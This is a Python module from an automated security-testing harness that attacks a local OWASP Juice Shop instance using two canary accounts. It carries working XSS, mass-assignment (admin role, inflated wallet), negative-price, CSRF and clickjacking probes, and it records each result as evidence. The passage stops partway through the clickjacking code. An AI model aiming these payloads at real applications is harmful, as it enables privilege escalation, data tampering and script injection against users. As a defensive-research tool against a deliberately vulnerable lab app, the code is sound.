#!/usr/bin/env python3
"""run8_engine.py — Run 8 FASE 2: authenticated offensive engines.

Engines implemented for this run (FASE 2a–2i subset, wired into bb_loop via
the authenticated executor below):

  2a scoreboard_oracle  — GET /api/Challenges before/after probe batches;
                          diff solved; associate challenge to probe (used as
                          MEASUREMENT oracle only, never to generate hypotheses).
  2b authenticated A/B  — AuthExecutor logs in canary A/B once (tokens in
                          memory), probes with Cookie transport, canary object
                          for BOLA/IDOR, mass-assignment on test-owned objects.
  2d payload library    — safe non-destructive payloads per class (from
                          offensive/payloads.py catalog) with pos/neg oracles.
  2g compose/anomaly    — compose 2+ benign observations into a hypothesis;
                          baseline per endpoint + deviation detector.

Budget: 600 requests / 30 min. Zero destructive operations on preexisting
data; mutations only on test-owned objects created in this run.
"""
from __future__ import annotations

import json
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))

from bb_loop import run_loop, execute_via_gate
from bb_observation_store import append_observation

STATE = Path("/tmp/opencode/run8")
BASE = "http://localhost:3000"
ACCOUNTS = {
    "A": {"email": "run8a@test.local", "password": "Run8!CanaryA2026"},
    "B": {"email": "run8b@test.local", "password": "Run8!CanaryB2026"},
}


# ---------------------------------------------------------------- 2b auth

class AuthExecutor:
    """Authenticated real executor: two test-owned accounts, Cookie transport.

    - Logs in A and B once at startup (tokens held in memory only).
    - Each action carries an "identity" hint (A/B/anon) selecting transport.
    - Provisions test-owned objects (address, basket item) on first use so
      mutations only ever touch objects created in this run.
    - Non-destructive: GET/POST only; no DELETE/PUT on preexisting objects.
    """

    def __init__(self, base_url: str = BASE, state_dir: Path = STATE,
                 timeout: int = 15, run_id: str = "run12",
                 evidence_enabled: bool = True):
        self.base_url = base_url.rstrip("/")
        self.state_dir = Path(state_dir)
        self.timeout = timeout
        self.run_id = run_id
        self.evidence_enabled = evidence_enabled
        self.tokens: dict[str, str] = {}
        self.basket_ids: dict[str, int] = {}
        self.user_ids: dict[str, int] = {}
        self.test_owned: dict[str, int] = {}  # kind -> id
        self.calls = 0
        self.fetches_deliberados = 0
        self.discovered_routes: list[str] = []
        self.baseline: dict[str, dict] = {}   # endpoint -> baseline behaviour
        self.browser_oracle = None
        self.evidence_probe_ids: list[str] = []

    def _http(self, path: str, method: str = "GET", data: dict | None = None,
              identity: str = "anon") -> tuple[int, str]:
        url = f"{self.base_url}{path}"
        body = json.dumps(data).encode() if data is not None else None
        req = urllib.request.Request(url, data=body, method=method,
                                     headers={"Content-Type": "application/json",
                                              "Accept": "application/json"})
        if identity in self.tokens:
            # Juice Shop surfaces disagree on transport: /api/* accepts
            # Bearer, /rest/user/whoami needs Cookie. Send both.
            req.add_header("Cookie", f"token={self.tokens[identity]}")
            req.add_header("Authorization", f"Bearer {self.tokens[identity]}")
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                # Run 10: 65536 cap truncated /api/Challenges (69KB) and
                # broke scoreboard parsing; raise to 512KB.
                return resp.status, resp.read(524288).decode("utf-8", errors="replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read(65536).decode("utf-8", errors="replace")
        except (urllib.error.URLError, OSError):
            return 0, ""

    def login(self, alias: str) -> bool:
        acc = ACCOUNTS[alias]
        # Register (test-owned); if exists, login still works.
        self._http("/api/Users", "POST", {
            "email": acc["email"], "password": acc["password"],
            "passwordRepeat": acc["password"],
        }, identity="anon")
        status, body = self._http("/rest/user/login", "POST", {
            "email": acc["email"], "password": acc["password"]})
        if status == 200:
            try:
                auth = json.loads(body)["authentication"]
                self.tokens[alias] = auth["token"]
                if auth.get("bid") is not None:
                    self.basket_ids[alias] = int(auth["bid"])
                # Decode the JWT payload only to learn the numeric user id
                # (never persist the token). Authentication proof itself is
                # always taken from /rest/user/whoami at probe time.
                try:
                    import base64
                    payload = auth["token"].split(".")[1]
                    payload += "=" * (-len(payload) % 4)
                    claims = json.loads(base64.urlsafe_b64decode(payload))
                    uid = (claims.get("data") or {}).get("id")
                    if uid is not None:
                        self.user_ids[alias] = int(uid)
                except Exception:
                    pass
                return True
            except (json.JSONDecodeError, KeyError):
                pass
        return False

    def provision(self, kind: str, payload: dict,
                  identity: str = "A") -> int | None:
        """Create a test-owned object; returns its id or None."""
        status, body = self._http(f"/api/{kind}", "POST", payload,
                                  identity=identity)
        if status in (200, 201):
            try:
                obj = json.loads(body)
                # Juice Shop wraps responses: {"status","data":{...}}.
                inner = obj.get("data", obj) if isinstance(obj, dict) else obj
                if isinstance(inner, list) and inner:
                    inner = inner[0]
                oid = inner.get("id") if isinstance(inner, dict) else None
                if oid is not None:
                    self.test_owned[kind] = int(oid)
                return self.test_owned.get(kind)
            except (json.JSONDecodeError, TypeError, ValueError):
                return None
        return None

    # ---- Run 12: probe-time evidence helpers ----
    @staticmethod
    def _body_excerpt(body: str, limit: int = 700) -> str:
        try:
            return str(body or "")[:limit]
        except Exception:
            return ""

    @staticmethod
    def _marker_present(marker: str, body: str) -> bool:
        if not marker:
            return False
        import re as _re
        norm = lambda v: _re.sub(r"\s+", "", str(v))
        return norm(marker) in norm(body or "")

    def _whoami_proof(self, identity: str) -> dict:
        """Fetch an identity proof; never persist token/cookie values."""
        status, body = self._http("/rest/user/whoami", "GET", None, identity)
        parsed = None
        try:
            parsed = json.loads(body)
        except (json.JSONDecodeError, TypeError):
            parsed = None
        user = parsed.get("user") if isinstance(parsed, dict) else None
        uid = user.get("id") if isinstance(user, dict) else None
        expected = self.user_ids.get(identity)
        verified = bool(status == 200 and uid is not None
                        and (expected is None or int(uid) == int(expected)))
        if identity == "anon":
            verified = status in (200, 401)
        return {
            "endpoint": "/rest/user/whoami",
            "response_sanitized": {
                "status": status,
                "user_id": uid,
                "alias": identity,
            },
            "campo_que_prova_identidade": (
                f"alias={identity} user.id={uid} expected={expected} "
                f"status={status}"),
            "verified": verified,
        }

    def _persist_evidence(self, record: dict, requested_verdict: str,
                          result: dict) -> dict:
        """Persist at probe time and attach immutable evidence metadata."""
        out = dict(result)
        if not self.evidence_enabled:
            out["verdict"] = requested_verdict
            out["evidence_enabled"] = False
            return out
        from bb_evidence import EvidenceRecorder, new_probe_id, SUPPORTED_CLASSES
        classe = record.get("classe", "generic")
        if classe not in SUPPORTED_CLASSES:
            classe = "generic"
            record["classe"] = classe
        probe_id = new_probe_id(self.run_id, classe)
        recorder = EvidenceRecorder(self.state_dir, probe_id)
        final = recorder.persist(record, requested_verdict)
        self.evidence_probe_ids.append(probe_id)
        meta = recorder.metadata({"verdict": requested_verdict})
        # metadata returns the frozen final verdict and validation details
        out.update(meta)
        out["evidence_probe_id"] = probe_id
        out["evidence_class"] = classe
        out["verdict"] = final
        return out

    def _evidence_class_for(self, kind: str | None) -> str:
        return {
            # Generic list-level probes are not object-paired; only the
            # verified object probe carries the strict BOLA evidence class.
            "bola": "generic",
            "bola_object": "bola",
            "mass_assignment": "mass_assignment",
            "business_logic": "business_logic",
            "xss": "xss",
            "browser_xss_reflected": "xss",
            "browser_xss_dom": "xss",
            "browser_xss_stored": "xss",
            "browser_csrf": "csrf",
            "browser_clickjacking": "clickjacking",
            "sensitive_data": "sensitive_data",
            "race": "race",
            "compose": "compose",
            "anomaly": "anomaly",
        }.get(kind or "", "generic")

    def _build_generic_evidence(self, action: dict, route: str, method: str,
                                identity: str, status: int, body: str,
                                neg_status: int | None, neg_body: str,
                                data: dict | None,
                                requested_verdict: str,
                                verdict_info: dict | None) -> dict:
        from bb_evidence import request_sanitized
        kind = action.get("probe_kind")
        classe = self._evidence_class_for(kind)
        resp = {"status": status,
                "body_excerpt": self._body_excerpt(body)}
        control = {
            "request_sanitized": request_sanitized(
                method, route, None, {}),
            "response_evidence": {
                "status": neg_status if neg_status is not None else 0,
                "body_excerpt": self._body_excerpt(neg_body)},
            "diff_explicito": f"probe_status={status} control_status={neg_status}",
        }
        if kind == "sensitive_data":
            tri = {}
            for alias in ("anon", "A", "B"):
                if alias == identity:
                    tri[alias] = {"status": status}
                else:
                    t_st, _ = self._http(route, "GET", None, alias)
                    tri[alias] = {"status": t_st}
            resp["tri_response"] = tri
            fields = []
            try:
                parsed = json.loads(body)
                inner = parsed.get("data", parsed) if isinstance(parsed, dict) else parsed
                if isinstance(inner, list) and inner and isinstance(inner[0], dict):
                    fields = sorted(inner[0].keys())
                elif isinstance(inner, dict):
                    fields = sorted(inner.keys())
            except (json.JSONDecodeError, TypeError, AttributeError):
                fields = []
            resp["fields_exposed"] = fields[:20]
        elif kind == "business_logic":
            resp["normal"] = {"status": neg_status,
                              "body_excerpt": self._body_excerpt(neg_body)}
            resp["anomalous"] = {"status": status,
                                 "body_excerpt": self._body_excerpt(body)}
            resp["invariant_violated"] = bool(
                status in (200, 201)
                and neg_status is not None and neg_status not in (200, 201))
        elif kind == "mass_assignment":
            resp["privileged_field"] = action.get("privileged_field", "role")
            resp["admin_capability_verified"] = False
        record = {
            "probe_id": "placeholder",
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "classe": classe,
            "surface": route,
            "actor_alias": identity,
            "request_sanitized": request_sanitized(method, route, data, {}),
            "response_evidence": resp,
            "control": control,
            "identity_proof": self._whoami_proof(identity),
            "impacto": str(action.get("impacto")
                           or (verdict_info or {}).get("impacto")
                           or "unrecorded"),
            "reproducao": (
                f"{method} {route} as {identity} -> {status}; "
                f"control -> {neg_status}"),
            "verdict": requested_verdict,
        }
        return record

    def _bola_object_probe(self, action: dict) -> dict:
        """Run paired A/B/anon reads against two fresh test-owned objects."""
        route = action["route"]
        own_route = action.get("own_control_route", "")
        attacker = action.get("identity", "A")
        owner_alias = action.get("owner_alias", "B")
        owner_marker = action.get("owner_marker", "")
        attacker_id = action.get("attacker_id")
        owner_id = action.get("owner_id")
        kind = action.get("probe_kind", "bola_object")

        pos_st, pos_body = self._http(route, "GET", None, attacker)
        owner_st, owner_body = self._http(route, "GET", None, owner_alias)
        own_st, own_body = self._http(own_route, "GET", None, attacker)
        anon_st, anon_body = self._http(route, "GET", None, "anon")
        self.fetches_deliberados += 4

        marker_ok = self._marker_present(owner_marker, pos_body)
        if route not in self.discovered_routes and pos_st == 200:
            self.discovered_routes.append(route)
        if route not in self.baseline:
            self.baseline[route] = {"status": pos_st, "bytes": len(pos_body)}

        from bb_finding import DifferentialProbe, confirm_differential
        from bb_evidence import request_sanitized
        probe = DifferentialProbe(
            kind="bola", route=route, method="GET", identity=attacker,
            oracle_pos=action.get("oracle_pos", "foreign test-owned object readable"),
            oracle_neg=action.get("oracle_neg", "401/403 for non-owner/anon"),
            impacto=action.get("impacto", "cross-user object read"),
            reproducao=f"GET {route} as {attacker} -> {pos_st}",
            pos_status=pos_st, neg_status=anon_st,
            pos_evidence=("owner_marker_present" if marker_ok else ""),
            neg_evidence=f"anon={anon_st}")
        vi = confirm_differential(probe)
        conditions = (
            200 <= pos_st < 300
            and 200 <= owner_st < 300
            and 200 <= own_st < 300
            and anon_st in (400, 401, 403, 404)
            and marker_ok
            and attacker_id is not None and owner_id is not None
            and attacker_id != owner_id
            and bool(action.get("test_owned")))
        requested = "confirmed" if conditions else "candidate"
        id_proof = self._whoami_proof(attacker)

        def _pair(st, body):
            return {"status": st, "body_excerpt": self._body_excerpt(body)}
        record = {
            "probe_id": "placeholder",
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "classe": "bola",
            "surface": route,
            "actor_alias": attacker,
            "request_sanitized": request_sanitized("GET", route, None, {}),
            "response_evidence": {
                "status": pos_st,
                "paired_responses": {
                    "a_on_b": _pair(pos_st, pos_body),
                    "b_on_b": _pair(owner_st, owner_body),
                    "a_on_a": _pair(own_st, own_body),
                    "anon_on_b": _pair(anon_st, anon_body),
                },
            },
            "control": {
                "request_sanitized": request_sanitized("GET", route, None, {}),
                "response_evidence": {"status": anon_st,
                                      "body_excerpt": self._body_excerpt(anon_body)},
                "diff_explicito": (f"a_on_b={pos_st} b_on_b={owner_st} "
                                   f"a_on_a={own_st} anon_on_b={anon_st}"),
            },
            "identity_proof": id_proof,
            "impacto": action.get("impacto", "cross-user test-owned object read"),
            "reproducao": (f"GET {route} as {attacker} -> {pos_st}; "
                           f"owner {owner_alias} -> {owner_st}; "
                           f"attacker own {own_route} -> {own_st}; anon -> {anon_st}"),
            "verdict": requested,
            "attacker_id": attacker_id,
            "owner_id": owner_id,
            "owner_marker": owner_marker,
            "object_type": action.get("object_type"),
            "test_owned": True,
            "paired_conditions": {
                "a_on_b_2xx": 200 <= pos_st < 300,
                "b_on_b_2xx": 200 <= owner_st < 300,
                "a_on_a_2xx": 200 <= own_st < 300,
                "anon_denied": anon_st in (400, 401, 403, 404),
                "owner_marker_present": marker_ok,
            },
        }
        out = {
            "endpoint": route, "method": "GET", "status": pos_st,
            "evidencia_sanitizada": (
                f"GET {route} as {attacker} -> {pos_st}; "
                f"owner={owner_st}; own={own_st}; anon={anon_st}; "
                f"marker={marker_ok}"),
            "provisional_finding": False,
            "finding_seed": {"classe": action.get("classe", "A"),
                             "limite": action.get("limite", "default")},
            "discovered_routes": self.discovered_routes,
            "verdict": requested,
            "oracle_pos": action.get("oracle_pos", ""),
            "oracle_neg": action.get("oracle_neg", ""),
            "identity": attacker,
            "impacto": action.get("impacto", "cross-user object read"),
            "differential": vi,
            "identity_proof": bool(id_proof.get("verified")),
            "bola_conditions": record["paired_conditions"],
        }
        return self._persist_evidence(record, requested, out)

    def __call__(self, action: dict, gate_out: dict) -> dict:
        self.calls += 1
        route = action.get("route", "/")
        method = action.get("method", "GET")
        identity = action.get("identity", "A")
        if gate_out.get("verdict", "proceed") != "proceed":
            out = {"endpoint": route, "method": method, "status": 0,
                   "evidencia_sanitizada": f"gate {gate_out.get('verdict')}: não executado",
                   "provisional_finding": False}
            # Run 10: gate-blocked probes still get a verdict (blocked)
            # when they declare a probe_kind, so the loop's differential
            # branch records them instead of dropping the signal.
            if action.get("probe_kind"):
                from bb_finding import DifferentialProbe, confirm_differential
                probe = DifferentialProbe(
                    kind=action["probe_kind"], route=route, method=method,
                    identity=identity,
                    oracle_pos=action.get("oracle_pos", ""),
                    oracle_neg=action.get("oracle_neg", ""),
                    impacto=action.get("impacto", "unrecorded"),
                    reproducao=f"{method} {route} as {identity} (gate blocked)",
                    pos_status=None, neg_status=None,
                    pos_evidence="", neg_evidence="")
                vi = confirm_differential(probe)
                out.update({"verdict": vi["verdict"],
                            "oracle_pos": vi["oracle_pos"],
                            "oracle_neg": vi["oracle_neg"],
                            "identity": vi["identidade"],
                            "impacto": vi["impacto"],
                            "differential": vi})
            return out
        self.fetches_deliberados += 1

        # Engine-specific probe bodies for known surfaces.
        data = None
        kind = action.get("probe_kind")
        if kind == "mass_assignment":
            data = {"email": f"ma-{int(time.time())}@test.local",
                    "password": "MassAssign!2026",
                    "role": "admin", "isAdmin": True,
                    "deluxeToken": True, "walletBalance": 999999}
        elif kind == "business_logic":
            data = {"quantity": -1, "price": -999, "Coupon": "TEST10"}
        elif kind == "xss":
            data = {"q": "<script>alert(1)</script>",
                    "Comment": "<script>alert('run10')</script>"}
        elif kind == "race":
            data = {"ProductId": 1, "quantity": 1}

        # Run 12: paired object-level BOLA probe on fresh test-owned objects.
        if kind == "bola_object":
            return self._bola_object_probe(action)

        # Run 11 FASE 2: browser probes via headless Chromium.
        browser_kind = kind and kind.startswith("browser_")
        if browser_kind:
            return self._browser_probe(action, route, method, identity, kind)

        status, body = self._http(route, method, data, identity)

        # Run 10: run the negative control for differential verdicts.
        neg_status, neg_body = None, ""
        if kind:
            control_identity = action.get("control", "anon")
            control_data = data
            if kind == "mass_assignment":
                control_data = {"email": f"ctl-{int(time.time())}@test.local",
                                "password": "ControlPass!2026"}
            elif kind == "business_logic":
                control_data = {"quantity": 1, "price": 10}
            elif kind == "xss":
                control_data = {"q": "plain text", "Comment": "plain text"}
            elif kind == "race":
                control_data = {"ProductId": 2, "quantity": 1}
            neg_status, neg_body = self._http(
                route, method, control_data,
                "anon" if control_identity == "anon" else control_identity)
            self.fetches_deliberados += 1

        if status == 200 and route not in self.discovered_routes:
            self.discovered_routes.append(route)

        # Baseline per endpoint (2g anomaly): first observation is baseline.
        if route not in self.baseline:
            self.baseline[route] = {"status": status, "bytes": len(body)}

        evidencia = f"{method} {route} [{identity}] -> {status}, {len(body)} bytes"
        verdict_info = None
        if kind:
            from bb_finding import DifferentialProbe, confirm_differential
            pos_ev = f"{status}, {len(body)}b"
            neg_ev = (f"{neg_status}, {len(neg_body)}b"
                      if neg_status is not None else "")
            if kind == "mass_assignment":
                # Sanitized role/capability evidence only; never persist token.
                try:
                    parsed = json.loads(body)
                    inner = parsed.get("data", parsed) if isinstance(parsed, dict) else {}
                    role = inner.get("role") if isinstance(inner, dict) else None
                    deluxe = inner.get("deluxeToken") if isinstance(inner, dict) else None
                    if role or deluxe:
                        pos_ev = f"role={role or 'none'} deluxeToken={bool(deluxe)}"
                except (json.JSONDecodeError, AttributeError):
                    pass
            if kind == "anomaly":
                base = self.baseline.get(route)
                if base and (base["status"] != status or
                             abs(base["bytes"] - len(body)) > 200):
                    pos_ev = f"drift from baseline {base}"
                else:
                    pos_ev = ""
            probe = DifferentialProbe(
                kind=kind, route=route, method=method, identity=identity,
                oracle_pos=action.get("oracle_pos", ""),
                oracle_neg=action.get("oracle_neg", ""),
                impacto=action.get("impacto", "unrecorded"),
                reproducao=f"{method} {route} as {identity} -> {status}",
                pos_status=status, neg_status=neg_status,
                pos_evidence=pos_ev, neg_evidence=neg_ev)
            verdict_info = confirm_differential(probe)
            # Run 12: anomaly signals and generic list-level "bola" checks do
            # not carry object-level proof; they can never request confirmed.
            if kind == "anomaly" and verdict_info.get("verdict") == "confirmed":
                verdict_info = dict(verdict_info)
                verdict_info["verdict"] = "candidate"
        provisional = status == 200 and len(body) > 50
        out = {"endpoint": route, "method": method, "status": status,
               "evidencia_sanitizada": evidencia,
               "provisional_finding": provisional,
               "finding_seed": {"classe": action.get("classe", "A"),
                                "limite": action.get("limite", "default")},
               "discovered_routes": self.discovered_routes}
        if verdict_info:
            out.update({"verdict": verdict_info["verdict"],
                        "oracle_pos": verdict_info["oracle_pos"],
                        "oracle_neg": verdict_info["oracle_neg"],
                        "identity": verdict_info["identidade"],
                        "impacto": verdict_info["impacto"],
                        "identity_proof": bool(kind == "mass_assignment"
                                                 and "role=admin" in pos_ev.lower()
                                                 and status < 300
                                                 and neg_status is not None
                                                 and neg_status != status),
                        "differential": verdict_info})
            requested = verdict_info["verdict"]
            record = self._build_generic_evidence(
                action, route, method, identity, status, body,
                neg_status, neg_body, data, requested, verdict_info)
            out = self._persist_evidence(record, requested, out)
        return out

    def _get_browser_oracle(self):
        if self.browser_oracle is None:
            from bb_browser import BrowserOracle
            self.browser_oracle = BrowserOracle(
                self.base_url,
                artifacts_dir=self.state_dir / "evidence" / "artifacts",
                timeout=max(15, self.timeout))
        return self.browser_oracle

    def close_browser(self) -> None:
        if self.browser_oracle is not None:
            try:
                self.browser_oracle.close()
            except Exception:
                pass
            self.browser_oracle = None

    def _create_fresh_feedback_with_comment(self, alias: str,
                                            comment: str) -> dict:
        """Create a fresh test-owned feedback object (never reuse shared rows)."""
        cap_st, cap_body = self._http("/rest/captcha", identity=alias)
        if cap_st != 200:
            return {"created": False, "status": cap_st}
        try:
            cap = json.loads(cap_body)
        except json.JSONDecodeError:
            return {"created": False, "status": cap_st}
        uid = self.user_ids.get(alias)
        payload = {"comment": comment, "rating": 5, "UserId": uid,
                   "captchaId": cap.get("captchaId"),
                   "captcha": cap.get("answer")}
        st, body = self._http("/api/Feedbacks", "POST", payload,
                              identity=alias)
        if st not in (200, 201):
            return {"created": False, "status": st}
        try:
            obj = json.loads(body)
            inner = obj.get("data", obj) if isinstance(obj, dict) else obj
            if isinstance(inner, list) and inner:
                inner = inner[0]
            fid = inner.get("id") if isinstance(inner, dict) else None
        except (json.JSONDecodeError, AttributeError):
            fid = None
        if fid is None:
            return {"created": False, "status": st}
        # Verify ownership via public list and record the new test object.
        lst_st, lst_body = self._http("/api/Feedbacks", identity=alias)
        found = None
        if lst_st == 200:
            try:
                rows = json.loads(lst_body)
                rows = rows.get("data", rows) if isinstance(rows, dict) else rows
                found = next((r for r in rows if isinstance(r, dict)
                              and r.get("id") == fid), None)
            except (json.JSONDecodeError, TypeError):
                found = None
        row = {"run_id": self.run_id, "object_type": "feedback",
               "alias": alias, "id": fid, "owner_user_id": uid,
               "owner_alias": alias, "created_status": st,
               "verification": {"list_status": lst_st,
                                "contains_object": bool(found),
                                "user_id": found.get("UserId") if found else None,
                                "verified": bool(found and
                                                 found.get("UserId") == uid)},
               "test_owned": True}
        try:
            from bb_evidence import write_test_objects
            from pathlib import Path as _Path
            repo_state = _Path(__file__).resolve().parent.parent / "STATE"
            write_test_objects(repo_state / "test_objects.json", [row],
                               run_id=self.run_id)
            write_test_objects(self.state_dir / "test_objects.json", [row],
                               run_id=self.run_id)
        except Exception:
            pass
        return {"created": True, "id": fid, "status": st,
                "verified": row["verification"]["verified"], "row": row}

    def _browser_probe(self, action: dict, route: str, method: str,
                      identity: str, kind: str) -> dict:
        """Run 12: real browser oracles (execution / cross-origin / framing)."""
        from bb_finding import DifferentialProbe, confirm_differential
        from bb_evidence import request_sanitized
        import uuid as _uuid
        from urllib.parse import quote

        oracle = self._get_browser_oracle()
        base = self.base_url
        token = self.tokens.get(identity) if identity in ("A", "B") else None
        auth = (token, self.basket_ids.get(identity)) if token else None
        impact = action.get("impacto", "browser-observed client-side issue")
        marker = f"run12-{kind.split('_')[-1]}-{_uuid.uuid4().hex[:6]}"

        if kind in ("browser_xss_reflected", "browser_xss_dom",
                    "browser_xss_stored"):
            control_res = None
            stored = None
            if kind == "browser_xss_reflected":
                payload = f"<script>alert('{marker}')</script>"
                pos_url = f"{base}/#/search?q={quote(payload)}"
                neg_url = f"{base}/#/search?q=benign-{marker}"
            elif kind == "browser_xss_dom":
                payload = f"<iframe src=\"javascript:alert('{marker}')\">"
                pos_url = f"{base}/#/search?q={quote(payload)}"
                neg_url = f"{base}/#/search?q=benign-{marker}"
            else:
                payload = f"<img src=x onerror=alert('{marker}')>"
                pos_url = f"{base}/#/administration"
                neg_url = pos_url
                # Negative control before inserting the payload feedback.
                control_res = oracle.xss_observe(
                    neg_url, marker, f"{self.run_id}-{marker}-ctl",
                    auth=auth, wait_s=1.5)
                stored = self._create_fresh_feedback_with_comment(
                    identity, f"{payload} run12 stored canary {marker}")
                if not (stored.get("created") and stored.get("verified")):
                    return self._browser_blocked(
                        route, method, identity,
                        "blocked-por-policy: isolated test-owned feedback not verified")
            pos = oracle.xss_observe(
                pos_url, marker, f"{self.run_id}-{marker}-pos",
                auth=auth, wait_s=1.5)
            if control_res is None:
                control_res = oracle.xss_observe(
                    neg_url, marker, f"{self.run_id}-{marker}-ctl",
                    auth=auth, wait_s=1.5)
            pos_exec = pos.get("execution") or {}
            ctl_exec = control_res.get("execution") or {}
            positive = any(pos_exec.get(k) for k in
                           ("dialog", "callback", "dom_marker"))
            control_clean = not any(ctl_exec.get(k) for k in
                                    ("dialog", "callback", "dom_marker"))
            artifacts_ok = all(
                pos.get(k) and Path(str(pos.get(k))).is_file()
                and Path(str(pos.get(k))).stat().st_size > 0
                for k in ("screenshot_path", "dom_path"))
            requested = ("confirmed" if positive and control_clean
                         and artifacts_ok and pos.get("available")
                         else "candidate")
            vi = confirm_differential(DifferentialProbe(
                kind="xss", route=route, method=method, identity=identity,
                oracle_pos=action.get("oracle_pos", "script execution observed"),
                oracle_neg=action.get("oracle_neg", "no execution in control"),
                impacto=impact,
                reproducao=f"navigate {pos_url} in headless Chromium; execution={pos_exec}",
                pos_status=200, neg_status=200,
                pos_evidence=json.dumps(pos_exec) if positive else "",
                neg_evidence=(json.dumps(ctl_exec) if not control_clean
                              else "no execution")))
            record = {
                "classe": "xss", "surface": route,
                "actor_alias": identity,
                "request_sanitized": request_sanitized(
                    "GET", route,
                    {"payload_marker": marker, "payload": payload[:200]}, {}),
                "response_evidence": {
                    "status": 200,
                    "url": pos_url,
                    "payload_marker": marker,
                    "execution": pos_exec,
                    "payload_marker_in_dom": bool(pos.get("payload_marker_in_dom")),
                    "screenshot_path": pos.get("screenshot_path"),
                    "dom_path": pos.get("dom_path"),
                    "log_path": pos.get("log_path"),
                    "stored_test_object": stored,
                },
                "control": {
                    "request_sanitized": request_sanitized("GET", route, None, {}),
                    "response_evidence": {
                        "status": 200,
                        "execution": ctl_exec,
                        "screenshot_path": control_res.get("screenshot_path"),
                        "dom_path": control_res.get("dom_path"),
                    },
                    "diff_explicito": (
                        f"positive_execution={positive} control_execution={not control_clean}"),
                },
                "identity_proof": self._whoami_proof(identity),
                "impacto": impact,
                "reproducao": (
                    f"GET {pos_url} in headless Chromium as {identity}; "
                    f"observed execution={pos_exec}; control clean={control_clean}"),
                "verdict": requested,
            }
            out = self._browser_result(
                route, method, identity, vi,
                f"{kind} {marker} positive={positive} control_clean={control_clean}")
            out["status"] = 200
            return self._persist_evidence(record, requested, out)

        if kind == "browser_csrf":
            # Cross-origin real browser form submission against a test-owned
            # (fresh) object. Before/after state is read as the victim.
            target_url = f"{base}{route}"
            before_st, before_body = self._http("/api/Addresss", identity=identity)
            before_ids = []
            if before_st == 200:
                try:
                    obj = json.loads(before_body)
                    rows = obj.get("data", []) if isinstance(obj, dict) else []
                    before_ids = sorted(r.get("id") for r in rows
                                        if isinstance(r, dict))
                except (json.JSONDecodeError, TypeError):
                    before_ids = []
            csrf_city = f"Run12CSRF-{marker}"
            res = oracle.cross_origin_fetch(
                target_url, "POST",
                {"country": "BR", "city": csrf_city,
                 "comment": f"run12 csrf canary {marker}",
                 "lastname": "Canary", "firstname": "Run12",
                 "homePhone": "11900000000", "mobilePhone": "11900000001"},
                f"{self.run_id}-{marker}-csrf", auth_token=token,
                form_mode=True, wait_s=1.5, auth_cookie=False)
            after_st, after_body = self._http("/api/Addresss", identity=identity)
            after_ids = []
            if after_st == 200:
                try:
                    obj = json.loads(after_body)
                    rows = obj.get("data", []) if isinstance(obj, dict) else []
                    after_ids = sorted(r.get("id") for r in rows
                                       if isinstance(r, dict))
                except (json.JSONDecodeError, TypeError):
                    after_ids = []
            new_ids = [i for i in after_ids if i not in before_ids]
            if new_ids:
                try:
                    from bb_evidence import write_test_objects
                    from pathlib import Path as _Path
                    rows = []
                    for nid in new_ids:
                        rows.append({
                            "run_id": self.run_id,
                            "object_type": "address", "alias": identity,
                            "id": nid,
                            "owner_user_id": self.user_ids.get(identity),
                            "owner_alias": identity,
                            "created_via": "cross_origin_browser_form",
                            "verification": {"verified": True,
                                             "source": "before_after_diff"},
                            "test_owned": True})
                    if rows:
                        write_test_objects(
                            self.state_dir / "test_objects.json", rows,
                            run_id=self.run_id)
                except Exception:
                    pass
            cross_origin = bool(
                res.get("origin") and res.get("origin") != base)
            effect = bool(new_ids)
            requested = ("confirmed" if cross_origin and effect
                         and res.get("available") else "candidate")
            vi = confirm_differential(DifferentialProbe(
                kind="compose", route=route, method="POST", identity=identity,
                oracle_pos="cross-origin form changes test-owned state",
                oracle_neg="cross-origin form leaves state unchanged",
                impacto=impact,
                reproducao=f"cross-origin form {res.get('origin')} -> {target_url}",
                pos_status=200 if effect else 400,
                neg_status=400 if not effect else 200,
                pos_evidence=f"new_address_ids={new_ids}" if effect else "",
                neg_evidence="state_unchanged" if not effect else ""))
            record = {
                "classe": "csrf", "surface": route, "actor_alias": identity,
                "request_sanitized": request_sanitized("POST", route, None, {}),
                "response_evidence": {
                    "status": 200,
                    "cross_origin": cross_origin,
                    "attacker_origin": res.get("origin"),
                    "target_origin": base,
                    "effect_observed": effect,
                    "before_state": {"address_ids": before_ids},
                    "after_state": {"address_ids": after_ids},
                    "new_address_ids": new_ids,
                    "token_validated": False,
                    "origin_validated": False,
                    "auth_transport": "localStorage_token_no_cookie",
                    "screenshot_path": res.get("screenshot_path"),
                    "dom_path": res.get("dom_path"),
                    "log_path": res.get("log_path"),
                },
                "control": {
                    "request_sanitized": request_sanitized("POST", route, None, {}),
                    "response_evidence": {
                        "status": 200 if not effect else 400,
                        "state_unchanged": not effect,
                    },
                    "diff_explicito": f"before={before_ids} after={after_ids}",
                },
                "identity_proof": self._whoami_proof(identity),
                "impacto": impact,
                "reproducao": (
                    f"cross-origin form POST {target_url} from {res.get('origin')} "
                    f"as {identity}; new_address_ids={new_ids}"),
                "verdict": requested,
            }
            out = self._browser_result(
                route, method, identity, vi,
                f"browser_csrf cross_origin={cross_origin} effect={effect}")
            return self._persist_evidence(record, requested, out)

        if kind == "browser_clickjacking":
            target_url = f"{base}{route}"
            res = oracle.clickjacking_observe(
                target_url, f"{self.run_id}-{marker}-click", wait_s=2.0)
            headers_missing = bool(res.get("headers_missing"))
            framed = bool(res.get("framed"))
            interactive = bool(res.get("interactive_sensitive_action"))
            control_blocked = bool(res.get("control_blocked"))
            requested = ("confirmed" if headers_missing and framed
                         and interactive and control_blocked
                         and res.get("available") else "candidate")
            vi = confirm_differential(DifferentialProbe(
                kind="compose", route=route, method="GET", identity=identity,
                oracle_pos="frame renders and sensitive action is interactive",
                oracle_neg="DENY control frame is blocked",
                impacto=impact,
                reproducao=f"render {target_url} in cross-origin iframe",
                pos_status=200 if (framed and interactive) else 400,
                neg_status=200 if control_blocked else 400,
                pos_evidence=("framed+interactive" if framed and interactive else ""),
                neg_evidence=("deny_control_blocked" if control_blocked else "")))
            record = {
                "classe": "clickjacking", "surface": route,
                "actor_alias": identity,
                "request_sanitized": request_sanitized("GET", route, None, {}),
                "response_evidence": {
                    "status": res.get("target_status", 200),
                    "headers": res.get("headers"),
                    "headers_missing": headers_missing,
                    "framed": framed,
